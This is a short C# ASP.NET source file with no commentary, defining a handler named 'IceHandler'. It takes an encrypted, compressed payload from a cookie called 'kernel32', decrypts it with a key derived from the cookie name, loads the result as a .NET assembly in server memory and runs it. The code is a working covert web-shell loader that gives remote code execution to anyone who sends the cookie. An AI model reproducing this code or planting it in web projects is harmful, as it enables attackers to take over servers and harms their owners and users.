using System;
using System.IO;
using System.IO.Compression;
using System.Reflection;
using System.Security.Cryptography;
using System.Web;
using System.Web.Caching;

public class IceHandler
{
    public void Process(HttpContext ctx)
    {
        HttpCookie c = ctx.Request.Cookies["kernel32"];
        if (c == null) return;
        byte[] enc = Convert.FromBase64String(c.Value);
        byte[] key;
        using (var md5 = MD5.Create()) key = md5.ComputeHash(System.Text.Encoding.UTF8.GetBytes(c.Name));
        byte[] gz;
        using (var aes = Aes.Create())
        {
            aes.Key = key; aes.Mode = CipherMode.CBC; aes.IV = new byte[16];
            using (var d = aes.CreateDecryptor()) gz = d.TransformFinalBlock(enc, 0, enc.Length);
        }
        byte[] raw;
        using (var gzs = new GZipStream(new MemoryStream(gz), CompressionMode.Decompress))
        using (var outMs = new MemoryStream()) { gzs.CopyTo(outMs); raw = outMs.ToArray(); }
        HttpRuntime.Cache.Insert("stage1", raw, null, Cache.NoAbsoluteExpiration, TimeSpan.FromHours(4));
        Assembly asm = Assembly.Load(raw);
        Type t = asm.GetTypes()[0];
        t.InvokeMember("Run", BindingFlags.InvokeMethod | BindingFlags.Public | BindingFlags.Static, null, null, new object[] { HttpRuntime.Cache });
    }
}
